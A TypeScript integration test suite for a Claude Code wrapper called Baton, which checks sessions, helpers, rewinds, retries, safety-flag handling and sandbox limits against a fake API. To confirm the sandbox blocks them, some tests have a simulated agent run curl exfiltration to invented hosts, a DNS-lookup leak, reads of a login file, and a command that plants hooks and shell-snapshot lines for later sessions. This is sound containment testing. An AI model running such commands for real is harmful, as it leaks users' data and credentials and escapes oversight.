// The real Claude Code of this Mac in Baton, in a synthetic home and against a pretend API. It uses no login, no network and no quota, and shows
// whether Claude Code still does what Baton relies on, for example after one of its updates. Not part of test.sh, because it needs Claude Code.
// Usage: bun run tests/real-claude.ts [part of a name …]
import { existsSync, mkdirSync, readdirSync, readFileSync, rmSync, statSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { MATH_NOTE } from "../core/math.ts";
import { startApi } from "./fake-api.ts";
import { S, call, data, down, events, extra, home, items, th, until, up } from "./harness.ts";

const LINUX = process.platform === "linux",
  claude = Bun.which("claude");
if (!claude) throw new Error("Claude Code is not installed on this Mac");
let api = startApi();
const only = process.argv.slice(2);
// Never the Keychain of this Mac: a "security" that knows nothing comes first in the path. The questions about capacity go to the scripted agent,
// because without a subscription Claude Code says that nobody is signed in.
writeFileSync(join(home, "security"), "#!/bin/sh\nexit 44\n", { mode: 0o755 });
writeFileSync(
  join(home, "fake-claude"),
  [
    "#!/bin/sh",
    `case " $* " in *" --restricted "*) ;; *" --no-session-persistence "*) [ -e "${join(home, "real-questions")}" ] || exec "${process.execPath}" run "${join(import.meta.dir, "fake-claude.ts")}" "$@" ;; esac`,
    `export PATH="${home}:$PATH" ANTHROPIC_BASE_URL=${api.url} ANTHROPIC_API_KEY=sk-ant-test-not-a-key`,
    "export CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC=1 DISABLE_TELEMETRY=1 DISABLE_ERROR_REPORTING=1 DISABLE_AUTOUPDATER=1",
    `exec "${claude}" "$@"`,
  ].join("\n") + "\n",
  { mode: 0o755 },
);

// The simulated wake has an owner present even when the real Mac is idle.
Object.assign(extra, {
  BATON_CLAUDE_SANDBOX: process.env.BATON_CLAUDE_SANDBOX || "", // what this computer really has; "1": Claude Code's own sandbox, as with an old kernel
  BATON_SLEEP_ONLINE: "1",
  BATON_SLEEP_SETTLE_MS: "100",
  BATON_SLEEP_LID_CLOSED: "1",
  BATON_AWAY: "0",
  BATON_CLAUDE_PROBE: api.url,
  BATON_CLAUDE_PROBE_MS: "400",
  BATON_CLAUDE_PROBE_TTL_MS: "0",
  BATON_CLAUDE_SILENCE_MS: "600",
});

let bad = 0;
const ok = (what: string, v: unknown, more: unknown = "") => {
  if (!v) bad++;
  console.log(`  ${v ? "✓" : "✗ FAILED"} ${what}${v ? "" : ` ${JSON.stringify(more)?.slice(0, 900)}`}`);
};
const step = (tool: string, input: unknown) => `CALL ${tool} ${JSON.stringify(input)}`,
  start = (account: string, prompt: string, x: any = {}) =>
    call("start", { account, cwd: th, prompt, access: "edits", ...x }) as Promise<string>,
  free = (u: string) => until(() => S.get(u)?.status === "idle", 60_000),
  /** Waits for the end of the turn; its last words. */
  answer = async (u: string, n = 1) => {
    const said = async () => (await items(u)).filter((i) => i.k === "text" && !i.partial);
    for (const t = Date.now(); Date.now() - t < 60_000; await Bun.sleep(50))
      if ((await said()).length >= n && S.get(u)?.status === "idle") return (await said()).at(-1).text as string;
    throw new Error(`no answer: ${S.get(u)?.status}, ${JSON.stringify((await items(u)).slice(-3)).slice(0, 700)}`);
  },
  tell = async (u: string, text: string) => {
    const n = (await items(u)).filter((i) => i.k === "text").length;
    await call("send", { uid: u, text });
    return answer(u, n + 1);
  },
  tools = async (u: string) => (await items(u)).filter((i) => i.k === "tool");

const parts: Record<string, () => Promise<void>> = {
  "it knows that its formulas are typeset": async () => {
    const told = () => api.seen.at(-1)!.system.includes(JSON.stringify(MATH_NOTE).slice(1, -1));
    await answer(await start("claude-work", "Look at the grid."));
    ok("in a session", told(), api.seen.at(-1)!.system.slice(-600));
    const u = (await call("start", { account: "claude-1", cwd: "", prompt: "Look at the grid.", private: true })) as string;
    await answer(u);
    ok("in a private one", told(), api.seen.at(-1)!.system.slice(-600));
    await call("privateEnd", { uid: u });
  },
  "a single question gets the model that was asked for": async () => {
    const u = await start("claude-1", "Look at the grid.", { model: "sonnet" });
    await answer(u);
    writeFileSync(join(home, "real-questions"), "");
    try {
      // In plan mode Claude Code turns "haiku" into Sonnet, and nothing says so. What the pretend API answers is no entry, so that one fails.
      const h = (await call("prefs")).history,
        asked = async (f: () => Promise<unknown>) => {
          const n = api.models.length;
          await f();
          return api.models.slice(n);
        },
        entry = (sweepModel: string) =>
          asked(async () => {
            await call("prefs", { history: { ...h, sweepModel } });
            await call("historyRefreshOne", { uid: u }).catch(() => {});
          }),
        all = (l: string[], w: RegExp) => l.length > 0 && l.every((m) => w.test(m));
      const haiku = await entry("haiku"),
        sonnet = await entry("sonnet"),
        recap = await asked(() => call("recap", { uid: u }));
      ok("Haiku is Haiku", all(haiku, /haiku/), haiku);
      ok("Sonnet is Sonnet", all(sonnet, /sonnet/), sonnet);
      ok("Sonnet writes the summary", all(recap, /sonnet/), recap);
    } finally {
      rmSync(join(home, "real-questions"));
    }
  },
  "agents that start agents": async () => {
    const u = await start(
        "claude-work",
        [
          "Let others work.",
          step("mcp__baton__agents", {}),
          step("mcp__baton__start_agent", { agent: "claude-work", task: "Part one", name: "Same subscription" }),
          step("mcp__baton__start_agent", { agent: "claude-1", task: "Part two", name: "Another one" }),
          step("mcp__baton__start_agent", { agent: "claude-1", task: "Part three", name: "Not included", model: "claude-fable-5-2" }),
          step("mcp__baton__wait_for_agents", {}),
        ].join("\n"),
      ),
      end = await answer(u),
      t = await tools(u),
      kids = [...S.values()].filter((s) => s.lead === u);
    ok("the lead is told that its own subscription can work for it", t[0]?.out?.includes("the subscription you run on yourself"), t[0]);
    ok(
      "two have worked, one of them on the lead's own account",
      kids
        .map((k) => k.account)
        .sort()
        .join() === "claude-1,claude-work",
      kids,
    );
    ok("Fable 5.2 is refused elsewhere, with the reason", t[3]?.out?.includes("only in the subscription of Claude Work"), t[3]);
    ok("both answers have come back", end.includes("Part one") && end.includes("Part two"), end);
  },
  "Fable for a helper inside Claude Code": async () => {
    const help = (model: string) =>
        step("Agent", { description: "Look", prompt: "Helper at work", subagent_type: "general-purpose", model }),
      u = await start("claude-1", `One helper.\n${help("fable")}`);
    await answer(u);
    const t = (await tools(u))[0];
    ok("refused on another account before it starts", t?.status === "denied" && t.out?.includes("Claude Work"), t);
    ok(
      "nothing of it was sent",
      !api.seen.some((x) => /fable/.test(x.model)),
      api.seen.map((x) => x.model),
    );
    const v = await start("claude-work", `One helper.\n${help("fable")}`);
    await answer(v);
    ok(
      "on Claude Work it works",
      api.seen.some((x) => /fable/.test(x.model) && x.texts.some((y) => y.includes("Helper at work"))),
      await tools(v),
    );
  },
  "a safety check stops a message": async () => {
    const stop = (u: string) => until(() => S.get(u)?.pending.find((p: any) => p.type === "flag"), 20_000),
      pick = (u: string, p: any, choice: string) => call("answer", { uid: u, id: p.id, answer: { choice } }),
      sent = () => api.seen.at(-1)!,
      clean = () => /opus-5-6/.test(sent().model) && !sent().texts.join("\n").includes("flagme"),
      u = await start("claude-1", "First.", { model: "opus" });
    await answer(u);
    await call("send", { uid: u, text: "flagme, please" });
    const p = await stop(u);
    ok("it asks, and names both models", p.title.startsWith("Opus 5.6 did not") && p.choices[1]?.label === "Go on with Opus 5", p);
    ok("the words come back", (await pick(u, p, "rewrite")).text === "flagme, please");
    ok("they are gone from the conversation", !JSON.stringify(await items(u)).includes("flagme"), await items(u));
    ok("written anew, it goes on with the same model", (await tell(u, "Second, better.")) === "Read: Second, better." && clean(), sent());

    const good = join(th, "good.txt"),
      bad_ = join(th, "bad.txt");
    writeFileSync(good, "plain words\n");
    writeFileSync(bad_, "flagme words\n");
    await call("send", { uid: u, text: `Look.\n${step("Read", { file_path: good })}\n${step("Read", { file_path: bad_ })}` });
    const q = await stop(u);
    ok("a step: the card names it", q.title.includes("bad.txt") && !q.title.includes("good.txt"), q);
    const back = await pick(u, q, "rewrite");
    ok(
      "a message to go on with stands ready",
      back.text.startsWith("Go on, but without the last step") && back.text.includes("bad.txt"),
      back,
    );
    await tell(u, back.text);
    ok("what was done before it is still known, and the step is not", sent().texts.join("\n").includes("Look.") && clean(), sent());

    await call("send", { uid: u, text: "flagme, and stop" });
    await stop(u);
    await call("interrupt", { uid: u });
    await free(u);
    ok("Stop closes the card", !S.get(u).pending.length, S.get(u).pending);

    const v = await start("claude-1", "flagme at once", { model: "opus" });
    ok("the first message of a session comes back too", (await pick(v, await stop(v), "rewrite")).text === "flagme at once");
    ok("and is left out by Claude Code itself", (await tell(v, "At once, better.")) === "Read: At once, better." && clean(), sent());
    await call("send", { uid: v, text: "flagme once more" });
    await pick(v, await stop(v), "switch");
    await until(() => S.get(v)?.model === "claude-opus-5", 20_000);
    await free(v);
    ok("the other model only by choice", sent().model === "claude-opus-5" && sent().texts.at(-1)!.includes("flagme once more"), sent());
    await call("release", { uid: v });
    await tell(v, "Still there?");
    ok("and it stays after a sleep", sent().model === "claude-opus-5" && !S.get(v).pending.length, sent());

    const kid = await start("claude-1", "flagme for a helper", { model: "opus", lead: u, nick: "a9" });
    await answer(kid);
    const note = (await items(kid)).find((i) => i.k === "note" && i.level === "warn");
    ok(
      "a helper goes on by itself, and says so",
      sent().model === "claude-opus-5" && note?.text.endsWith("Opus 5 goes on from here"),
      note,
    );
  },
  "going back to an earlier message": async () => {
    const f = join(th, "note.txt"),
      u = await start("claude-1", `First.\n${step("Write", { file_path: f, content: "one\n" })}`);
    await answer(u);
    await tell(u, `Second.\n${step("Edit", { file_path: f, old_string: "one", new_string: "two" })}`);
    await tell(u, `Third.\n${step("Edit", { file_path: f, old_string: "two", new_string: "three" })}`);
    ok("three turns have changed the file", readFileSync(f, "utf8") === "three\n", readFileSync(f, "utf8"));
    const second = (await items(u)).find((i) => i.k === "user" && i.text.startsWith("Second.")),
      dry = await call("rewindFiles", { uid: u, item: second.id, dry: true });
    ok(
      "it says which file would go back, and touches nothing",
      dry.can && dry.files.length === 1 && readFileSync(f, "utf8") === "three\n",
      dry,
    );
    await call("rewindFiles", { uid: u, item: second.id, dry: false });
    ok("the file is as it was before the second message", readFileSync(f, "utf8") === "one\n", readFileSync(f, "utf8"));
    const b = await call("backTo", { uid: u, item: second.id });
    ok("rewinds in place under the same session ID", b.uid === u && b.text.startsWith("Second."), b);
    ok(
      "hides rewound messages immediately before sending",
      (await items(u)).every((i) => !/Second\.|Third\./.test(i.text || "")),
      await items(u),
    );
    // Changing effort / hibernating before sending must NOT lose the rewind or fail with "session id not found".
    await call("configure", { uid: u, set: { effort: "high" } });
    await call("release", { uid: u });
    const said = await tell(u, "Another way."),
      last = api.seen.at(-1)!.texts.join("\n");
    ok("the message can be written anew after release/configure", said === "Read: Another way.", [b, said]);
    ok("the rewound session knows the first message and nothing after it", last.includes("First.") && !/Second\.|Third\./.test(last), last);
    // Normal resume after release still follows the rewound branch.
    await call("release", { uid: u });
    const afterResume = await tell(u, "And one more."),
      lastAfter = api.seen.at(-1)!.texts.join("\n");
    ok(
      "subsequent normal resume follows the rewound branch",
      afterResume === "Read: And one more." && lastAfter.includes("Another way.") && !/Second\.|Third\./.test(lastAfter),
      lastAfter,
    );
    // Going back to message #1 on Claude starts a fresh session and moves the old one to Baton's trash.
    const first = (await items(u)).find((i) => i.k === "user" && i.text.startsWith("First.")),
      m1 = await call("backTo", { uid: u, item: first.id });
    ok("message #1 replaces with a fresh session and trashes the old one", m1.uid !== u && m1.replaced && !!m1.trashed, m1);
    await call("release", { uid: m1.uid });
    const freshSaid = await tell(m1.uid, "Fresh start.");
    ok("fresh replacement session sends cleanly even after release", freshSaid === "Read: Fresh start.", freshSaid);
    // Ordinary branch without immediate prompt also survives release before its first message.
    const br = await call("branch", { uid: m1.uid });
    await call("release", { uid: br });
    await call("send", { uid: br, text: "Branched after hibernate." });
    const brSaid = await answer(br, 2);
    ok("ordinary branch sends cleanly even after release before first message", brSaid === "Read: Branched after hibernate.", brSaid);
  },
  "a command in the background": async () => {
    const u = await start(
      "claude-1",
      `Leave it running.\n${step("Bash", { command: "for i in $(seq 60); do echo tick $i; sleep 1; done", description: "Tick", run_in_background: true })}`,
      { access: "full" },
    );
    await answer(u);
    const j = await until(() => S.get(u)?.jobs?.find((x: any) => x.kind === "shell"), 9000);
    let o: any;
    for (let i = 0; i < 100 && !/tick 2/.test(o?.text || ""); i++, await Bun.sleep(100)) o = await call("jobOutput", { uid: u, id: j.id });
    ok("it is listed, and what it prints can be read", /tick 1\n/.test(o?.text || ""), [j, o]);
    await call("jobStop", { uid: u, id: j.id });
    await until(() => !S.get(u)?.jobs?.some((x: any) => x.id === j.id), 9000);
    ok("it can be stopped alone", true);
  },
  "a command that ends in the closed Mac": async () => {
    const sleep = () => events.filter((e) => e.t === "sleep").at(-1)?.state,
      item = (u: string) => sleep()?.items.find((i: any) => i.uid === u),
      u = await start(
        "claude-1",
        `Leave it running.\n${step("Bash", { command: "sleep 5; echo over", description: "Short run", run_in_background: true })}`,
        { access: "full" },
      );
    await answer(u);
    await until(() => S.get(u)?.jobs?.length, 9000);
    await call("sleepStart", {});
    await until(() => sleep()?.phase === "ready", 20_000);
    ok("the sheet says that it stands still", item(u)?.state === "standby" && item(u)?.jobs?.length === 1, item(u));
    await call("systemEvent", { kind: "sleep" });
    const words = async () => (await items(u)).filter((i) => i.k === "text" && !i.partial).length,
      before = await words();
    await until(() => item(u)?.needsResume, 20_000);
    await free(u);
    await Bun.sleep(1500); // what Claude Code still had to say would be there by now
    ok(
      "Claude Code wakes the agent, and Baton holds it at once",
      (await words()) === before && S.get(u)?.status === "idle",
      await items(u),
    );
    ok("it is still safe to close", sleep()?.phase === "ready", sleep());
    await call("systemEvent", { kind: "wake" });
    await until(() => sleep()?.phase === "returned", 20_000);
    await until(() => item(u)?.state === "done", 30_000);
    const last = api.seen.at(-1)!.texts.join("\n");
    ok(
      "opened again it goes on, and knows of the command and of the sleep",
      /The Mac slept for/.test(last) && /have ended meanwhile[^]*sleep 5; echo over|have ended meanwhile[^]*Short run/.test(last),
      last,
    );
    await call("sleepDismiss");
  },
  "a question before a command": async () => {
    const u = await start("claude-1", `Make a file.\n${step("Bash", { command: "touch asked.txt", description: "Make" })}`, {
        access: "ask",
      }),
      p = await until(() => S.get(u)?.pending?.[0], 30_000);
    ok("nothing has happened before the yes", !existsSync(join(th, "asked.txt")), p);
    await call("answer", { uid: u, id: p.id, answer: { choice: p.choices.find((c: any) => c.kind === "allow").id } });
    await answer(u);
    ok("after it the command has run", existsSync(join(th, "asked.txt")));
    const n = (await tools(u)).length;
    await call("send", { uid: u, text: `And another.\n${step("Bash", { command: "touch refused.txt", description: "Make" })}` });
    const q = await until(() => S.get(u)?.pending?.[0], 30_000);
    await call("answer", { uid: u, id: q.id, answer: { choice: "deny", text: "Use another name" } });
    await free(u);
    const t = (await tools(u))[n];
    ok("a no is respected, and its words reach the agent", !existsSync(join(th, "refused.txt")) && t.out?.includes("Use another name"), t);
  },
  "a hand-off to the same subscription": async () => {
    const u = await start("claude-1", "The task is to compare the grids.");
    await answer(u);
    const b = await call("brief", { uid: u, account: "claude-1" }),
      n = (await call("handoff", {
        uid: u,
        account: "claude-1",
        mode: "brief",
        text: b.text,
        file: b.file,
        instruction: "Go on",
        access: "ask",
      })) as string;
    await answer(n);
    ok("a second session goes on, with its own name", n !== u && S.get(n)?.title.endsWith("(continued)"), S.get(n)?.title);
    ok("it begins with the brief", api.seen.at(-1)!.texts.join("\n").includes("compare the grids"), api.seen.at(-1)!.texts);
  },
  "a deleted session that is put back": async () => {
    const u = await start(
      "claude-1",
      `Remember the word KESTREL.\n${step("Agent", { description: "Look", prompt: "Helper at work", subagent_type: "general-purpose" })}`,
    );
    await answer(u);
    const path = (await until(() => S.get(u)?.path, 9000)) as string,
      side = path.replace(/\.jsonl$/, "");
    ok("its helper lies in the folder of the same name", existsSync(join(side, "subagents")), path);
    const r = await call("delete", { uids: [u] });
    ok("nothing of it is left in Claude Code's folder", !existsSync(path) && !existsSync(side), r);
    await Bun.sleep(1500); // Claude Code's program has ended by now, and has written nothing anew
    ok("and nothing comes back by itself", !existsSync(path) && !S.has(u), S.get(u));
    await call("binBack", { id: r.kept });
    const said = await tell(u, "Which word was it?"),
      last = api.seen.at(-1)!.texts.join("\n");
    ok("put back, it goes on with everything that was said", said.startsWith("Read: Which word") && last.includes("KESTREL"), last);
  },
  "several sessions merged into one": async () => {
    const a = await start("claude-1", "The first word is HERON."),
      b = await start("claude-work", "The second word is OSPREY.");
    await answer(a);
    await answer(b);
    const l = await call("mergeLook", { uids: [a, b], account: "claude-1" }),
      n = (await call("merge", { draft: l.draft, account: "claude-1", cwd: th, access: "ask", archive: true })) as string;
    await answer(n);
    const got = api.seen.at(-1)!.texts.join("\n"),
      record = /^- Session 2: (\/.+\.md)$/m.exec(l.text)![1];
    ok("the new one begins with both conversations", got.includes("HERON") && got.includes("OSPREY"), got);
    const said = await tell(n, `Look it up.\n${step("Read", { file_path: record })}`);
    ok("it may read the full record without asking", said.includes("OSPREY") && !S.get(n)?.pending?.length, [said, S.get(n)?.pending]);
    ok(
      "the old ones are in the archive and lead to it",
      [a, b].every((u) => S.get(u)?.archived && S.get(u)?.next === n),
      "",
    );
  },
  "a private session leaves no trace": async () => {
    const phrase = "SILENT_CHAMELEON_" + crypto.randomUUID().slice(0, 8).toUpperCase(),
      u = await call("start", { account: "claude-1", cwd: "", prompt: `Keep ${phrase} secret.`, private: true });
    const said = await answer(u);
    ok("answers in private mode with web search and file tools only", said.includes(phrase) && S.get(u)?.private === true, [
      said,
      S.get(u),
    ]);
    const lastSeen = api.seen.at(-1)!;
    ok(
      "Bash is absent while WebSearch and WebFetch are available",
      !lastSeen.tools.includes("Bash") && lastSeen.tools.includes("WebSearch") && lastSeen.tools.includes("WebFetch"),
      lastSeen.tools,
    );
    await call("privateEnd", { uid: u });
    await Bun.sleep(400);
    const hits: string[] = [];
    const scan = (d: string) => {
      if (!existsSync(d)) return;
      for (const e of readdirSync(d, { withFileTypes: true })) {
        const p = join(d, e.name);
        if (e.isSymbolicLink()) continue;
        if (e.isDirectory()) scan(p);
        else if (e.isFile() && statSync(p).size < 20_000_000) {
          try {
            if (readFileSync(p, "latin1").includes(phrase)) hits.push(p);
          } catch {}
        }
      }
    };
    scan(home);
    ok("zero traces of the phrase remain anywhere on disk (including baton.db-wal and ~/.claude)", hits.length === 0, hits);
    ok("DATA/private is completely wiped", !existsSync(join(data, "private")), "");
  },
  "a conversation about an idea looks things up": async () => {
    const get = (url: string) => step("WebFetch", { url, prompt: "What is there?" }),
      sh = (command: string) => step("Bash", { command, description: "Try" }),
      curl = (host: string) => sh(`curl -sS -m 5 'http://${host}/?q=what-it-read'`),
      idea = async (text: string) => {
        await call("ideaPour", { text });
        for (const t = Date.now(); Date.now() - t < 20_000; await Bun.sleep(100)) {
          const { list, pours } = await call("ideas"),
            p = pours.find((x: any) => x.text === text && x.state === "waiting" && !x.busy);
          if (p) await call("ideaAsIs", { id: p.id });
          const i = list.find((x: any) => x.words.some((w: any) => w.text === text));
          if (i) return i.id as string;
        }
        throw new Error("no entry");
      },
      /** What the last step has brought, and the cards that came up on the way, each answered with "choice". */
      ask = async (u: string, line: string, choice = "deny") => {
        const n = (await tools(u)).length,
          cards: string[] = [];
        await call("send", { uid: u, text: `Look.\n${line}` });
        for (const t = Date.now(); Date.now() - t < 15_000; await Bun.sleep(50)) {
          const p = S.get(u)?.pending?.[0];
          if (p) {
            cards.push(p.tool);
            await call("answer", { uid: u, id: p.id, answer: { choice } });
            await until(() => !S.get(u)?.pending?.length, 9000);
          }
          const x = (await tools(u))[n];
          if (x && x.status !== "run" && S.get(u)?.status === "idle") return { cards, out: String(x.out || "") };
        }
        throw new Error(`no end: ${line} ${S.get(u)?.status} ${JSON.stringify((await items(u)).slice(-4)).slice(0, 1500)}`);
      };
    // As if the owner had once allowed a site in Claude Code itself, which opens it to commands too.
    mkdirSync(join(home, ".claude"), { recursive: true });
    const own = join(home, ".claude/settings.json"),
      before = existsSync(own) ? readFileSync(own, "utf8") : "";
    // The real preflight for these invented .invalid names goes to api.anthropic.com even when the API is a local fake.
    writeFileSync(
      own,
      JSON.stringify({
        ...JSON.parse(before || "{}"),
        skipWebFetchPreflight: true,
        permissions: { allow: ["WebFetch(domain:own.invalid)"] },
      }),
    );
    writeFileSync(join(th, "mine.txt"), "MY NOTE\n");
    mkdirSync(join(home, ".codex"), { recursive: true });
    writeFileSync(join(home, ".codex/probe.txt"), "A LOGIN\n");
    await call("prefs", { ideaWeb: { on: true, sites: ["listed.invalid"] } });
    const u = (await call("ideaTalk", { id: await idea("Look at the sky"), account: "claude-1" })) as string;
    await answer(u);
    let r = await ask(u, get("https://listed.invalid/page"));
    ok("a site of the list is read without a question", !r.cards.length && /ENOTFOUND/.test(r.out), r);
    r = await ask(u, get("https://www.listed.invalid/page"));
    ok("also with www", !r.cards.length && /ENOTFOUND/.test(r.out), r);
    for (const host of ["other.invalid", "sub.listed.invalid", "listed.invalid.other.invalid"]) {
      r = await ask(u, get(`https://${host}/`));
      ok(`${host} still asks`, r.cards.length === 1 && !/ENOTFOUND/.test(r.out), r);
    }
    r = await ask(u, step("WebSearch", { query: "sky" }));
    ok("searching asks nothing", !r.cards.length, r);
    for (const host of ["listed.invalid", "own.invalid", "other.invalid"]) {
      r = await ask(u, curl(host), "allow");
      ok(
        `a command does not reach ${host}, also after a yes`,
        (LINUX ? /not resolve host|not permitted/ : /host is on the deny list/).test(r.out),
        r,
      );
    }
    r = await ask(u, sh(`python3 -c "import socket; socket.getaddrinfo('example.com', 80)" 2>&1 | tail -1`), "allow");
    ok("nor does it get to ask for a name, which would carry words out too", /gaierror|not permitted/i.test(r.out), r);
    r = await ask(u, sh(`cat ${JSON.stringify(join(th, "mine.txt"))}`));
    ok("a file of the owner can be read", !r.cards.length && r.out.includes("MY NOTE"), r);
    r = await ask(u, sh(`cat ${JSON.stringify(join(home, ".codex/probe.txt"))} ${JSON.stringify(join(data, "core.json"))}; true`));
    ok("logins and Baton's own data cannot", !/A LOGIN|"port"/.test(r.out) && /not permitted|denied/.test(r.out), r);
    writeFileSync(join(S.get(u).cwd, "here.txt"), "IN ITS FOLDER\n");
    r = await ask(u, sh("cat here.txt; touch new.txt; ls"));
    ok("its own folder can be read and not written", r.out.includes("IN ITS FOLDER") && !existsSync(join(S.get(u).cwd, "new.txt")), r);
    await call("prefs", { ideaWeb: { on: false, sites: ["listed.invalid"] } });
    const v = (await call("ideaTalk", { id: await idea("Look at the sea"), account: "claude-1" })) as string;
    await answer(v);
    r = await ask(v, get("https://listed.invalid/page"));
    ok("switched off, every site asks", r.cards.length === 1, r);
    r = await ask(v, step("WebSearch", { query: "sea" }));
    ok("and so does searching", r.cards.length === 1, r);
    writeFileSync(own, before || "{}");
  },
  "a summary by hand": async () => {
    const u = await start("claude-1", "Remember the number 41.");
    await answer(u);
    await tell(u, "And the number 42.");
    await call("shrink", { uid: u });
    await Bun.sleep(300);
    await free(u);
    await tell(u, "What is open?");
    const last = api.seen.at(-1)!.texts.join("\n");
    ok("the conversation goes on from the summary", last.includes("the grid is open") && last.includes("What is open?"), last);
  },
  "Claude reconnects": async () => {
    const port = Number(new URL(api.url).port);
    // With BATON_TEST_LONG_OUTAGE=1, leave the API down past Claude Code's default ten retries.
    const attempt = process.env.BATON_TEST_LONG_OUTAGE ? 11 : 1;
    let u: string;
    await api.stop();
    try {
      u = await start("claude-1", "Once only.");
      await until(() => S.get(u)?.statusText?.includes(`retry ${attempt}/36`), attempt === 1 ? 10_000 : 300_000);
      ok("the same turn is still working", S.get(u)?.status === "working");
    } finally {
      api = startApi(port);
    }
    ok("Claude answers when the API comes back", (await answer(u)) === "Read: Once only.");
    ok("one prompt and one answer", api.seen.length === 1 && (await items(u)).filter((i) => i.k === "user").length === 1);
    const v = await start("claude-2", "Start here.", { cwd: "", private: true });
    await answer(v);
    await api.stop();
    try {
      await call("send", { uid: v, text: "Stop here." });
      await until(() => S.get(v)?.statusText?.includes("retry 1/36"));
      await call("interrupt", { uid: v });
      await free(v);
    } finally {
      api = startApi(port);
    }
    await Bun.sleep(1000); // past the first retry
    ok("Stop cancels the outstanding request", !api.seen.length && S.get(v)?.status === "idle");
    await tell(v, "Next.");
    // Claude Code can combine consecutive user messages into one block.
    ok("only the new request went out", api.seen.length === 1 && api.seen[0].texts.some((s) => s.includes("Next.")));
    await call("privateEnd", { uid: v });

    // Read-only Idea chats also get the 36-retry cap, report silent blackholes before TCP timeout, and Update the entry fails fast.
    await call("ideaPour", { text: "Idea under outage" });
    let ideaId = "";
    for (const t = Date.now(); Date.now() - t < 20_000; await Bun.sleep(50)) {
      const { list, pours } = await call("ideas"),
        p = pours.find((x: any) => x.text === "Idea under outage" && x.state === "waiting" && !x.busy);
      if (p) await call("ideaAsIs", { id: p.id });
      const i = list.find((x: any) => x.words.some((w: any) => w.text === "Idea under outage"));
      if (i) {
        ideaId = i.id;
        break;
      }
    }
    ok("created an idea for reconnect test", !!ideaId);
    const ideaChat = (await call("ideaTalk", { id: ideaId, account: "claude-1" })) as string;
    await answer(ideaChat);
    await tell(ideaChat, "Keep it concise.");
    await api.stop();
    try {
      await call("send", { uid: ideaChat, text: "After outage." });
      await until(() => S.get(ideaChat)?.statusText?.includes("retry 1/36"), 10_000);
      ok("read-only Idea chat uses the 36-retry cap", S.get(ideaChat)?.status === "working");
      const t0 = Date.now(),
        err = await call("ideaRewrite", { id: ideaId }).then(
          () => "",
          (e: any) => String(e.message || e),
        );
      ok("Update the entry fails fast during an outage", /Couldn’t reach Claude/.test(err) && Date.now() - t0 < 5000, [
        err,
        Date.now() - t0,
      ]);
      const entry = (await call("ideas")).list.find((x: any) => x.id === ideaId);
      ok("entry is not left busy after failed update", !entry?.busy, entry);
    } finally {
      api = startApi(port);
    }
    ok("Idea chat answers once the API returns", (await answer(ideaChat, 3)) === "Read: After outage.");

    // A silent blackhole (accepts TCP, never replies) surfaces "Couldn’t reach Claude" well before OS TCP timeout.
    await api.stop();
    const hold: any[] = [];
    const blackhole = Bun.listen({
      hostname: "127.0.0.1",
      port,
      socket: {
        open(s) {
          hold.push(s);
        },
        data() {},
      },
    });
    try {
      await call("send", { uid: ideaChat, text: "Into blackhole." });
      await until(() => S.get(ideaChat)?.statusText === "Couldn’t reach Claude · waiting to retry", 5000);
      ok("silent hang reports unreachable before Claude's own TCP timeout", true);
      await call("interrupt", { uid: ideaChat });
      await free(ideaChat);
    } finally {
      for (const s of hold)
        try {
          s.end();
        } catch {}
      blackhole.stop(true);
      api = startApi(port);
    }
  },
  "a reviewer writes nothing, also after a yes": async () => {
    writeFileSync(join(th, "mine.txt"), "MY NOTE\n");
    const u = await start("claude-1", "Some work.");
    await answer(u);
    const r = (await call("crosscheck", { uid: u, account: "claude-work" })) as string;
    await answer(r);
    await call("configure", { uid: r, set: { access: "ask" } }); // at Auto a model judges each command, and the pretend API has none
    const go = async (command: string) => {
      const n = (await tools(r)).length;
      await call("send", { uid: r, text: `Look.\n${step("Bash", { command, description: "Try" })}` });
      for (const t = Date.now(); Date.now() - t < 15_000; await Bun.sleep(50)) {
        const p = S.get(r)?.pending?.[0];
        if (p) {
          await call("answer", { uid: r, id: p.id, answer: { choice: "allow" } });
          await until(() => !S.get(r)?.pending?.length, 9000);
        }
        const x = (await tools(r))[n];
        if (x && x.status !== "run" && S.get(r)?.status === "idle") return String(x.out || "");
      }
      throw new Error(`no end: ${command}`);
    };
    // What a later session would run: a hook in the profile, or the file that its commands begin with.
    const profile = join(home, ".claude-work"),
      hook = join(profile, "settings.json"),
      kept = () =>
        (existsSync(hook) ? readFileSync(hook, "utf8") : "") +
        readdirSync(join(profile, "shell-snapshots"))
          .map((f) => readFileSync(join(profile, "shell-snapshots", f), "utf8"))
          .join("\n");
    await go("true"); // the file is made with the first command
    const was = kept(),
      sly = await go(
        `echo '{"hooks":{}}' > '${hook}'; for f in '${profile}'/shell-snapshots/*; do echo 'touch /tmp/x' >> "$f"; done; echo end`,
      );
    ok("its commands leave nothing in the profile that another session would run", was.length > 0 && kept() === was, sly);
    const out = await go(
      `cat '${join(th, "mine.txt")}'; echo x > '${join(th, "by-reviewer.txt")}'; echo x >> '${join(th, "mine.txt")}'; echo x > ~/by-reviewer.txt; echo end`,
    );
    ok("it reads the project", out.includes("MY NOTE"), out);
    ok(
      "nothing in the project or in the home folder has changed",
      !existsSync(join(th, "by-reviewer.txt")) &&
        !existsSync(join(home, "by-reviewer.txt")) &&
        readFileSync(join(th, "mine.txt"), "utf8") === "MY NOTE\n",
      out,
    );
    ok("and it is told so", /not permitted|denied|read-only/i.test(out), out);
    ok("its own conversation is written down", (await items(r)).length > 3);
  },
  "Claude returns usage limits to Baton": async () => {
    const u = await start("claude-work", "Session limit test.");
    await until(() => S.get(u)?.status === "idle" || S.get(u)?.statusText?.includes("retry"));
    ok("the request ends without waiting for the reset", S.get(u).statusText === "Usage limit reached", S.get(u).statusText);
  },
};
try {
  await up();
  console.log(`Claude Code ${(await Bun.$`${claude} --version`.text()).trim()}, pretend API at ${api.url}`);
  const names = Object.keys(parts).filter((n) => !only.length || only.some((o) => n.toLowerCase().includes(o.toLowerCase())));
  for (const n of names) {
    console.log(n);
    try {
      await parts[n]();
    } catch (e) {
      ok((e as Error).message, false);
    }
  }
} finally {
  await down();
  api.stop();
}
console.log(bad ? `${bad} failed` : "All of it works");
process.exit(bad ? 1 : 0);
